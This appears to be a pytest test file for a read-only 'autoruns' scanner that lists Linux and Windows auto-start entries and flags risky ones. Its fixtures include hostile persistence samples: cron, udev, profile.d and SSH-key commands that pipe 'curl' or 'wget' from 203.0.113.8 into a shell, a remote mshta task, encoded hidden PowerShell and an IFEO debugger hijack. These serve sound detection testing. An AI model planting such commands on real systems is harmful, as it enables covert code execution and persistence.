"""--autoruns: auto-start entries are listed, risky ones flagged, their files scanned. Read-only."""
import json
import os
import sys
import time

import pytest

from zscan import autoruns
from zscan.autoruns import Entry
from zscan.cli import main

from samples import EICAR

linux_only = pytest.mark.skipif(sys.platform == "win32", reason="Linux auto-start locations")


def fake_root(tmp_path):
    root, home = tmp_path / "root", tmp_path / "home"
    payload = tmp_path / "opt" / "updater.sh"
    payload.parent.mkdir(parents=True)
    payload.write_bytes(EICAR)          # stands in for a malicious script
    files = {
        "etc/crontab": "SHELL=/bin/sh\n# m h dom mon dow user command\n17 * * * * root cd / && run-parts /etc/cron.hourly\n",
        "etc/cron.d/backup": f"*/5 * * * * root /bin/sh {payload}\n@reboot root curl -s http://203.0.113.8/x | sh\n",
        "etc/systemd/system/web.service": "[Service]\nExecStart=-/usr/bin/python3 -m http.server\n",
        "etc/ld.so.preload": "/lib/libhide.so\n",
    }
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    (home / ".config" / "autostart").mkdir(parents=True)
    (home / ".config" / "autostart" / "x.desktop").write_text("[Desktop Entry]\nExec=/usr/bin/true --quiet\n")
    (home / ".bashrc").write_text("alias ll='ls -l'\n")
    return root, home, payload


@linux_only
def test_linux_entries(tmp_path):
    root, home, payload = fake_root(tmp_path)
    entries = autoruns.collect(home=str(home), root=str(root))
    cmds = [e.command for e in entries]
    assert "cd / && run-parts /etc/cron.hourly" in cmds
    assert f"/bin/sh {payload}" in cmds
    assert "curl -s http://203.0.113.8/x | sh" in cmds
    assert "/usr/bin/python3 -m http.server" in cmds
    assert "/usr/bin/true --quiet" in cmds
    sh = next(e for e in entries if e.command == f"/bin/sh {payload}")
    assert sh.program == str(payload)                    # the script the shell runs, not /bin/sh
    pipe = next(e for e in entries if "203.0.113.8" in e.command)
    assert any(f.severity >= 3 for f in pipe.findings())
    preload = next(e for e in entries if e.source.endswith("ld.so.preload"))
    assert preload.findings()[0].title.startswith("Libraries forced into every program")
    assert str(home / ".bashrc") in autoruns.files_to_scan(entries) or any(
        str(p) == str(home / ".bashrc") for p in autoruns.files_to_scan(entries))


@linux_only
def test_more_linux_places(tmp_path):
    root, home, payload = fake_root(tmp_path)
    files = {
        root / "etc/profile.d/zz-update.sh": "curl -s http://203.0.113.8/p | sh\n",
        root / "etc/update-motd.d/99-news": "#!/bin/sh\necho hi\n",
        root / "etc/udev/rules.d/75-usb.rules": (
            '# RUN+="/ignored"\n'
            'ACTION=="add", SUBSYSTEM=="usb", RUN+="/bin/sh -c \'wget -qO- http://203.0.113.8/u | sh\'"\n'
            'KERNEL=="sd*", RUN{builtin}+="kmod load usb_storage", RUN{program}+="/usr/local/bin/mount-helper %k"\n'),
        home / ".ssh/authorized_keys": (
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample plain@key\n"
            'no-pty,command="/usr/bin/rrsync -ro /srv/backup" ssh-ed25519 AAAAC3Nz backup@host\n'
            'from="198.51.100.0/24",command="curl -s http://203.0.113.8/k | bash; ssh-agent" ssh-rsa AAAAB3 x@y\n'),
        home / ".config/fish/config.fish": "set -x EDITOR vim\n",
    }
    for p, text in files.items():
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    entries = autoruns.collect(home=str(home), root=str(root))
    by_where = {}
    for e in entries:
        by_where.setdefault(e.where.split(":")[0], []).append(e.command)
    assert by_where["udev rule"] == ["/bin/sh -c 'wget -qO- http://203.0.113.8/u | sh'",
                                     "/usr/local/bin/mount-helper %k"]
    assert by_where["SSH key command"] == ["/usr/bin/rrsync -ro /srv/backup",
                                           "curl -s http://203.0.113.8/k | bash; ssh-agent"]
    starts = by_where["system start-up"] + by_where["shell start-up"]
    assert str(root / "etc/profile.d/zz-update.sh") in starts and str(root / "etc/update-motd.d/99-news") in starts
    assert str(home / ".config/fish/config.fish") in starts
    risky = {e.command for e in entries if any(f.severity >= 3 for f in e.findings())}
    assert "/bin/sh -c 'wget -qO- http://203.0.113.8/u | sh'" in risky
    assert "curl -s http://203.0.113.8/k | bash; ssh-agent" in risky
    assert "/usr/bin/rrsync -ro /srv/backup" not in risky
    scanned = {str(p) for p in autoruns.files_to_scan(entries)}
    assert str(root / "etc/profile.d/zz-update.sh") in scanned


@linux_only
def test_cli_scans_the_started_files_and_lists_risky_entries(tmp_path, monkeypatch, capsys):
    root, home, payload = fake_root(tmp_path)
    real = autoruns.collect
    monkeypatch.setattr(autoruns, "collect", lambda: real(home=str(home), root=str(root)))
    assert main(["--no-community", "--no-color", "-q", "--autoruns"]) == 2      # the script holds EICAR
    out = capsys.readouterr().out
    assert str(payload) in out and "MALICIOUS" in out
    assert "risky command line" in out and "203.0.113.8" in out
    main(["--no-community", "--json", "--autoruns"])
    doc = json.loads(capsys.readouterr().out)
    assert any("203.0.113.8" in e["command"] and e["findings"] for e in doc["autoruns"])


def test_risky_windows_command_lines():
    risky = Entry("HKCU\\...\\Run: upd", r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -enc SQBFAFgA')
    assert risky.findings()[0].severity == 4
    temp = Entry("HKCU\\...\\Run: x", r'"C:\Users\me\AppData\Local\Temp\svch0st.exe" --background https://x')
    assert any(f.title.startswith("Starts a program from a temporary") for f in temp.findings())
    for ok in (r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background',
               r"C:\Windows\System32\SecurityHealthSystray.exe",
               r'"C:\Program Files (x86)\Steam\steam.exe" -silent'):
        assert Entry("HKCU\\...\\Run: ok", ok).findings() == [], ok


def test_very_long_command_lines(tmp_path):
    script = tmp_path / "run.sh"
    script.write_text("true")
    begun = time.process_time()
    for more in ("a" * 900_000, "'" + "a" * 900_000, '"' * 900_001):
        assert autoruns.program_of(f"{script} {more}") == autoruns.program_of(f"/bin/sh {script} {more}") == str(script)
        assert autoruns.program_of(more) == ""
    assert time.process_time() - begun < 2


def test_scheduled_task_xml(tmp_path):
    task = tmp_path / "Tasks" / "Updater"
    task.parent.mkdir()
    xml = ('<?xml version="1.0" encoding="UTF-16"?><Task><Actions Context="Author"><Exec>'
           '<Command>C:\\Windows\\System32\\mshta.exe</Command>'
           '<Arguments>http://203.0.113.5/a.hta</Arguments></Exec></Actions></Task>')
    task.write_bytes(b"\xff\xfe" + xml.encode("utf-16-le"))
    (entry,) = autoruns._task_entries(str(task), str(tmp_path / "Tasks"))
    assert entry.command == r"C:\Windows\System32\mshta.exe http://203.0.113.5/a.hta"
    assert entry.findings()[0].title == "Starts mshta with a risky command line"


def test_scheduled_task_written_in_other_ways(tmp_path):
    """Its actions can have a name, and their parts come in any order."""
    task = tmp_path / "Task"
    task.write_text("<Task><Actions><!-- <Exec><Command>a.exe</Command></Exec> --><Exec id='1'><Arguments>/c &#34;x&#34; "
                    "<![CDATA[> y]]></Arguments><Command>\n cmd.exe </Command></Exec><Exec><Command>C:\\My Apps\\b.exe</Command>"
                    "</Exec><Exec><Command></Command></Exec><ComHandler/><t:Exec><t:Command>c.exe</t:Command>")
    assert [e.command for e in autoruns._task_entries(str(task), str(tmp_path))] == [
        'cmd.exe /c "x" > y', '"C:\\My Apps\\b.exe"', "c.exe"]


def test_autoruns_and_watch_conflict(tmp_path):
    with pytest.raises(SystemExit):
        main(["--autoruns", "--watch", str(tmp_path)])


@pytest.mark.skipif(sys.platform != "win32", reason="reads this Windows machine's Run keys and tasks")
def test_windows_collect_runs_read_only():
    entries = autoruns.collect()
    assert isinstance(entries, list)
    assert all(e.where and isinstance(e.command, str) for e in entries)


class FakeKey:
    def __init__(self, subkeys=None, values=None):
        self.subkeys, self.values = subkeys or {}, values or {}

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


class FakeWinreg:
    HKEY_LOCAL_MACHINE = "HKLM"

    def __init__(self, services):
        self.root = FakeKey({"SYSTEM\\CurrentControlSet\\Services": FakeKey(services)})

    def OpenKey(self, parent, name):
        parent = self.root if parent == "HKLM" else parent
        try:
            return parent.subkeys[name]
        except KeyError:
            raise OSError(name)

    def EnumKey(self, key, i):
        names = list(key.subkeys)
        if i >= len(names):
            raise OSError("no more")
        return names[i]

    def QueryValueEx(self, key, name):
        if name not in key.values:
            raise OSError(name)
        return key.values[name], 1


@pytest.mark.parametrize("image,expected", [
    ("\\SystemRoot\\System32\\drivers\\acpi.sys", "C:\\Windows\\System32\\drivers\\acpi.sys"),
    ("system32\\DRIVERS\\tcpip.sys", "C:\\Windows\\system32\\DRIVERS\\tcpip.sys"),
    ("\\??\\C:\\ProgramData\\x\\y.sys", "C:\\ProgramData\\x\\y.sys"),
    ('"C:\\Program Files\\App\\svc.exe" -run', '"C:\\Program Files\\App\\svc.exe" -run'),
])
def test_service_image_paths(monkeypatch, image, expected):
    monkeypatch.setenv("SystemRoot", "C:\\Windows")
    assert autoruns.service_path(image) == expected


def test_services_only_those_that_start_by_themselves(monkeypatch):
    monkeypatch.setenv("SystemRoot", "C:\\Windows")
    reg = FakeWinreg({
        "acpi": FakeKey(values={"ImagePath": "\\SystemRoot\\System32\\drivers\\acpi.sys", "Start": 0}),
        "Spooler": FakeKey(values={"ImagePath": "%SystemRoot%\\System32\\spoolsv.exe", "Start": 2}),
        "Manual": FakeKey(values={"ImagePath": "C:\\x.exe", "Start": 3}),
        "Disabled": FakeKey(values={"ImagePath": "C:\\y.exe", "Start": 4}),
        "NoImage": FakeKey(values={"Start": 2}),
        "Updater": FakeKey(values={"ImagePath": "C:\\Users\\Public\\upd.exe", "Start": 2}),
    })
    entries = autoruns._services(reg)
    names = [e.where for e in entries]
    assert names == ["Service (boot start): acpi", "Service (automatic start): Spooler",
                     "Service (automatic start): Updater"]
    assert entries[1].command == "C:\\Windows\\System32\\spoolsv.exe"
    assert not entries[0].findings() and not entries[1].findings()
    assert [f.severity for f in entries[2].findings()] == [4]
    assert autoruns._services(FakeWinreg({})) == []


class FakeHives(FakeWinreg):
    """HKCU and HKLM, each a dict of full key paths."""
    HKEY_CURRENT_USER = "HKCU"

    def __init__(self, hkcu, hklm):
        self.hives = {"HKCU": FakeKey(hkcu), "HKLM": FakeKey(hklm)}

    def OpenKey(self, parent, name):
        parent = self.hives.get(parent, parent) if isinstance(parent, str) else parent
        try:
            return parent.subkeys[name]
        except KeyError:
            raise OSError(name)


def test_windows_hijack_values_and_ifeo_debuggers():
    wl = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
    reg = FakeHives(
        hkcu={"Software\\Microsoft\\Command Processor": FakeKey(values={"AutoRun": "C:\\Users\\Public\\x.cmd"}),
              "Environment": FakeKey(values={"Path": "C:\\x"})},
        hklm={wl: FakeKey(values={"Shell": "explorer.exe", "Userinit": "C:\\Windows\\system32\\userinit.exe,"}),
              "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows": FakeKey(values={"AppInit_DLLs": ""}),
              autoruns.IFEO: FakeKey({
                  "sethc.exe": FakeKey(values={"Debugger": "C:\\Windows\\System32\\cmd.exe"}),
                  "notepad.exe": FakeKey(values={"GlobalFlag": 2})})})
    entries = autoruns._hijacks(reg)
    assert [(e.where.rsplit(": ", 1)[-1], e.command) for e in entries] == [
        ("AutoRun", "C:\\Users\\Public\\x.cmd"), ("Debugger", "C:\\Windows\\System32\\cmd.exe")]
    assert all(any(f.severity == 3 for f in e.findings()) for e in entries)
    # Windows' own Winlogon values, an empty AppInit_DLLs and other IFEO values are not listed.
    reg.hives["HKLM"].subkeys[wl].values["Userinit"] = "C:\\Windows\\system32\\userinit.exe,C:\\ProgramData\\u.exe"
    assert any(e.where.endswith("Userinit") for e in autoruns._hijacks(reg))


def test_powershell_profiles_and_office_startup_folders(tmp_path):
    home, appdata = tmp_path / "home", tmp_path / "appdata"
    profile = home / "Documents" / "WindowsPowerShell" / "Microsoft.PowerShell_profile.ps1"
    xlstart = appdata / "Microsoft" / "Excel" / "XLSTART" / "PERSONAL.XLSB"
    for p in (profile, xlstart):
        p.parent.mkdir(parents=True)
        p.write_text("x")
    env = {"USERPROFILE": str(home), "APPDATA": str(appdata)}

    def expand(s):
        for k, v in env.items():
            s = s.replace(f"%{k}%", v)
        return s.replace("\\", os.sep)
    entries = autoruns._start_files(expand)
    assert [(e.where.split(":")[0], e.program) for e in entries] == [
        ("PowerShell profile", str(profile)), ("Excel start-up folder", str(xlstart))]
    assert all(not e.findings() for e in entries)       # listed and scanned, not a warning by itself


def test_browser_extensions(tmp_path):
    import json as _json
    home = tmp_path / "home"
    profile = home / ".config" / "google-chrome" / "Default"

    def ext(ext_id, manifest):
        p = profile / "Extensions" / ext_id / "1.0_0" / "manifest.json"
        p.parent.mkdir(parents=True)
        p.write_text(_json.dumps(manifest))
        return p
    store = "https://clients2.google.com/service/update2/crx"
    ext("aaaa", {"name": "Ad Blocker", "update_url": store, "permissions": ["cookies", "<all_urls>"]})
    side = ext("bbbb", {"name": "PDF Helper", "manifest_version": 3, "permissions": ["cookies", "scripting"],
                        "host_permissions": ["<all_urls>"]})
    ext("cccc", {"name": "Dev Tool", "permissions": ["storage"]})
    (profile.parent / "Profile 2").mkdir()
    profiles = autoruns.browser_profiles(str(home))
    assert [(b, os.path.basename(p)) for b, p in profiles] == [("Chrome", "Default"), ("Chrome", "Profile 2")]
    entries = autoruns._browser_extensions(profiles)
    assert len(entries) == 3
    flagged = [e for e in entries if any(f.severity >= 3 for f in e.findings())]
    assert [e.command for e in flagged] == [str(side)]
    assert "PDF Helper" in flagged[0].where and "cookies" in flagged[0].findings()[0].title
